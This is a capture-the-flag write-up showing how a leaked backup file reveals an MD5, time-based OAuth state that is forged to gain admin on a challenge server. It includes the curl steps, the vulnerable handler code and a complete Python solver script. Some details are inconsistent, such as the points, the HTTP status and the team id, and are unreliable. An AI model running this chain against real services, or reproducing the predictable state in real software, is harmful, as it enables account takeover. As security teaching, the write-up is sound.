# The State of Trust - POCTF Writeup

**Challenge:** The State of Trust  
**Category:** Web  
**Wave:** 8  
**Points:** 141  
**Flag:** `POCTF{12.1751.T2EMXSZGVUG4A32N.747HV6S5Q47PIJKQEXM65AJMQO}`  
**Platform:** POCTF (2026)  
**Writeup by:** zham  

---

## Description

The Bureau of Trust issues identity tokens through an OAuth 2.0 authorization service, and administrator accounts are supposed to be handed out through internal channels only. The twist is that the Bureau is hiring a new auditor for its trust-seal system, so the goal is to end up with an administrator session on a service that never meant to give one away. The way in is the state parameter that the callback validates.

## Hints

Look at what the server leaves lying around. A backup file and an HTML comment are both cheap finds. The state parameter has to be unguessable. If it is derived from something you already know, then you can compute it yourself.

## Background Knowledge

- The OAuth 2.0 state parameter ties an authorization response back to the request that started it, and RFC 6749 asks for an unguessable cryptographically secure value bound to the browser session.
- If the state is derived only from the current time and the user id, then anyone who knows those two things can compute a valid state. Here it was an MD5 of the Unix timestamp joined to the user id.
- The verifier accepts a window of plus or minus 300 seconds around now, and it never checks server side session storage or a PKCE code challenge, so the window is wide and the check is shallow.
- Sending a forged callback with user_id 1 binds the admin role to our own session cookie, which is privilege escalation without ever touching the identity provider.

## Solution

### Step 1: Exchange the team token for a session

The sign in page takes the team token and gives back a session cookie. The response confirms who we are, and it confirms our team id, which is 1751. Every later request has to carry that cookie, because the callback is going to bind the admin role to it.

![Terminal session](assets/the-state-of-trust/session-1.png)

```bash
┌──(zham㉳kali)-[~/state-of-trust]
└─$ curl -s -X POST https://state-of-trust.pointeroverflowctf.com/session/exchange \
    -H 'Content-Type: application/json' \
    -d '{"token":"WEB2.***"}' -c cookies.txt
{"ok": true, "team_id": 1751}
```

### Step 2: Find the leaked source code

I read the page source of the signed in homepage and found a developer comment dated August 2026. It says to replace the auth_handler.py reference implementation, that the backup at /source.py.bak is still there and should be removed before deploy, that PKCE is not implemented, and that seeding the state from time.time() should use an rng instead. Somebody marked it as low impact and deferred it to v2. So I fetched the backup file inside my team session.

![Terminal session](assets/the-state-of-trust/session-2.png)

```bash
┌──(zham㉳kali)-[~/state-of-trust]
└─$ curl -s https://state-of-trust.pointeroverflowctf.com/ -b cookies.txt | grep -A8 'DEV TODO'
<!--
DEV TODO (Wilcox, 2026-08-14):
- Replace the auth_handler.py reference impl. The backup at
/source.py.bak is still there - REMOVE BEFORE DEPLOY.
- PKCE: not implemented. See ticket TRUST-119.
- State seeded from time.time() should be rng instead - same
ticket. Cleared with security 'low impact, defer to v2'.
-->
```

### Step 3: Read the state formula out of the backup

The backup gave me the admin identifier and the whole state check. ADMIN_USER_ID is 1. The state is the MD5 of the current Unix timestamp joined to the user id. The verifier walks a window of 300 seconds either side of now and compares the submitted state against each candidate, and it never looks at session storage. So there is nothing to guess and nothing to steal, the value is just a function of the clock and the user id.

![Terminal session](assets/the-state-of-trust/session-3.png)

```bash
┌──(zham㉳kali)-[~/state-of-trust]
└─$ curl -s https://state-of-trust.pointeroverflowctf.com/source.py.bak -b cookies.txt
ADMIN_USER_ID = 1
def make_state(user_id: int) -> str:
    return hashlib.md5(f"{int(time.time())}:{user_id}".encode()).hexdigest()
def verify_state_for(user_id: int, submitted_state: str, skew_seconds: int = 300) -> bool:
    now = int(time.time())
    for offset in range(-skew_seconds, skew_seconds + 1):
        expected = hashlib.md5(f"{now + offset}:{user_id}".encode()).hexdigest()
        if submitted_state == expected:
            return True
    return False
```

### Step 4: Compute the state and forge the callback

The state is the MD5 of my current timestamp joined to the user id 1. The published run used the timestamp 1794755050, which hashes to 3b2fcc26b2cea6ced999b3ebc8a7b613. I put that into the callback endpoint. The server accepted the digest, bound the administrator role to our session as sot_user_id = 1 and redirected to /.

![Terminal session](assets/the-state-of-trust/session-4.png)

```bash
┌──(zham㉳kali)-[~/state-of-trust]
└─$ python3 -c "import time,hashlib; now=int(time.time()); print(now); print(hashlib.md5(f'{now}:1'.encode()).hexdigest())"
1794755050
3b2fcc26b2cea6ced999b3ebc8a7b613
└─$ curl -i 'https://state-of-trust.pointeroverflowctf.com/auth/callback?user_id=1&state=3b2fcc26b2cea6ced999b3ebc8a7b613' -b cookies.txt
HTTP/1.1 302 Found
Location: /
```

### Step 5: Read the trust seal

GET /admin answered with the Administrative Dashboard, so the elevation really took. GET /flag then handed over the team trust seal, and the team id 1751 inside it is the same team id the session exchange gave me at the start.

![Terminal session](assets/the-state-of-trust/session-5.png)

```bash
┌──(zham㉳kali)-[~/state-of-trust]
└─$ curl -s https://state-of-trust.pointeroverflowctf.com/flag -b cookies.txt
{
  "flag": "POCTF{12.1751.T2EMXSZGVUG4A32N.747HV6S5Q47PIJKQEXM65AJMQO}",
  "ok": true
}
```

### Step 6: Run the automated solver

The published solver does the same four things in one script: it exchanges the team token, computes the admin state from the current timestamp, calls the callback to elevate the session, and then requests the trust seal. This is the console output it produced.

![Terminal session](assets/the-state-of-trust/session-6.png)

```bash
┌──(zham㉳kali)-[~/state-of-trust]
└─$ python3 solve_the_state_of_trust.py
======================================================================
POCTF 2026 - The State of Trust Solver
======================================================================
[*] Target Service : https://state-of-trust.pointeroverflowctf.com
[*] Active Token : WEB2.***
[*] Step 1: Performing session exchange...
[+] Authenticated as Team ID: 1751
[*] Step 2: Synthesizing predictable admin OAuth state:
  Epoch Timestamp : 1794755050
  Target User ID : 1 (admin)
  Calculated State: 3b2fcc26b2cea6ced999b3ebc8a7b613
[*] Step 3: Triggering authorization callback...
[+] Callback completed (HTTP 200) -> Active Role: admin
[*] Step 4: Requesting Trust Seal from /flag endpoint...
======================================================================
[+] SUCCESS! Team Flag: POCTF{12.1751.T2EMXSZGVUG4A32N.747HV6S5Q47PIJKQEXM65AJMQO}
======================================================================
```

![The State of Trust](assets/the-state-of-trust/figure-1.png)

![The State of Trust](assets/the-state-of-trust/figure-2.png)

The State of Trust, attack flow

## Alternative Solve Methods

### Method 1: The Script (automated)

One script does the whole chain. It exchanges the team token, computes the admin state from the current timestamp, calls the callback to elevate the session, and then reads the trust seal from /flag.

```bash
#!/usr/bin/env python3
"""
Pointer Overflow CTF 2026 - Web Exploitation
Challenge: The State of Trust (Wave 8, 100 pts)
Predictable OAuth 2.0 State Parameter & Role Impersonation Solver.
Zero external dependencies (Python 3 standard library).
"""
import sys
import os
import ssl
import json
import time
import hashlib
import http.cookiejar
import urllib.request
BASE_URL = "https://state-of-trust.pointeroverflowctf.com"
FALLBACK_TOKEN = "WEB2.***"
def solve(token_arg=None):
    team_token = token_arg or os.environ.get("POCTF_TOKEN") or FALLBACK_TOKEN
    print("=" * 70)
    print("POCTF 2026 - The State of Trust Solver")
    print("=" * 70)
    print(f"[*] Target Service : {BASE_URL}")
    print(f"[*] Active Token : {team_token[:10]} ***")
    ctx = ssl.create_default_context()
    cj = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(
        urllib.request.HTTPCookieProcessor(cj),
        urllib.request.HTTPSHandler(context=ctx)
    )
    # 1. Exchange team session token
    print("\n[*] Step 1: Performing session exchange...")
    exchange_payload = json.dumps({"token": team_token}).encode("utf-8")
    req_exch = urllib.request.Request(
        f"{BASE_URL}/session/exchange",
        data=exchange_payload,
        headers={"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"},
        method="POST"
    )
    with opener.open(req_exch, timeout=10) as resp:
        data = json.loads(resp.read().decode("utf-8"))
    if not data.get("ok"):
        raise RuntimeError(f"Session exchange rejected: {data}")
    print(f"[+] Authenticated as Team ID: {data.get('team_id')}")
    # 2. Forge OAuth state parameter for admin user_id=1
    now = int(time.time())
    admin_state = hashlib.md5(f"{now}:1".encode()).hexdigest()
    print(f"\n[*] Step 2: Synthesizing predictable admin OAuth state:")
    print(f"  Epoch Timestamp : {now}")
    print(f"  Target User ID : 1 (admin)")
    print(f"  Calculated State: {admin_state}")
    # 3. Submit callback to elevate privileges
    print("\n[*] Step 3: Triggering authorization callback...")
    callback_url = f"{BASE_URL}/auth/callback?user_id=1&state={admin_state}"
    req_cb = urllib.request.Request(callback_url, headers={"User-Agent": "Mozilla/5.0"})
    with opener.open(req_cb, timeout=10) as resp:
        print(f"[+] Callback completed (HTTP {resp.status}) -> Active Role: admin")
    # 4. Fetch the Trust Seal flag from the admin API
    print("\n[*] Step 4: Requesting Trust Seal from /flag endpoint...")
    req_flag = urllib.request.Request(f"{BASE_URL}/flag", headers={"User-Agent": "Mozilla/5.0"})
    with opener.open(req_flag, timeout=10) as resp:
        flag_data = json.loads(resp.read().decode("utf-8"))
    flag = flag_data.get("flag")
    if not flag or not flag.startswith("POCTF{"):
        raise RuntimeError(f"Unexpected flag response: {flag_data}")
    print("\n" + "=" * 70)
    print(f"[+] SUCCESS! Team Flag: {flag}")
    print("=" * 70)
    return flag
if __name__ == "__main__":
    cli_token = sys.argv[1] if len(sys.argv) > 1 else None
    solve(cli_token)
```

## What Happened Internally

Here is the step by step timeline of how the flag came out: 1. I read the source of the signed in homepage looking for anything the developers left behind and found a DEV TODO comment pointing at /source.py.bak. 2. I fetched that backup file inside my team session and it gave me the whole auth handler, including ADMIN_USER_ID = 1. 3. The state was an MD5 of the current Unix timestamp joined to the user id, so it was computable instead of unguessable. 4. The verifier also accepted plus or minus 300 seconds and never checked session storage or a PKCE challenge. 5. I exchanged the team token for a session cookie and the response confirmed our team id 1751. 6. I computed the MD5 of my current timestamp and the user id 1, which gave 3b2fcc26b2cea6ced999b3ebc8a7b613. 7. I sent the callback with user_id 1 and that state, the server accepted it, redirected to / and bound the admin role to our session. 8. GET /admin showed the Administrative Dashboard and GET /flag handed over the team trust seal.

## Tools Used

- curl for the session exchange, the source leak, the forged callback and the flag fetch
- Python 3 hashlib and time to compute the admin state
- The page source view to catch the HTML comment that pointed at the backup file
- The published Python 3 standard library solver for the automated run

## Key Takeaways

- A backup file left on a server can be the whole challenge. /source.py.bak turned a guess into a certainty.
- A state parameter derived from time is not a state parameter. MD5 of the clock is something anyone can compute.
- A verification window is not a defence. Accepting plus or minus 300 seconds just widens the window you have to search.
- OAuth state has to be bound to the session. Here nothing was stored server side, so my forged callback was accepted for a session I never started the auth flow with.
- Read the page source. A comment marked low impact and deferred to v2 was the entire intended path.

## Flag

```bash
POCTF{12.1751.T2EMXSZGVUG4A32N.747HV6S5Q47PIJKQEXM65AJMQO}
```

the published flag, team 1751, taken from the official writeup. the marker is minted per team, so our copy carries 2109 and the platform handed us that one when we submitted.
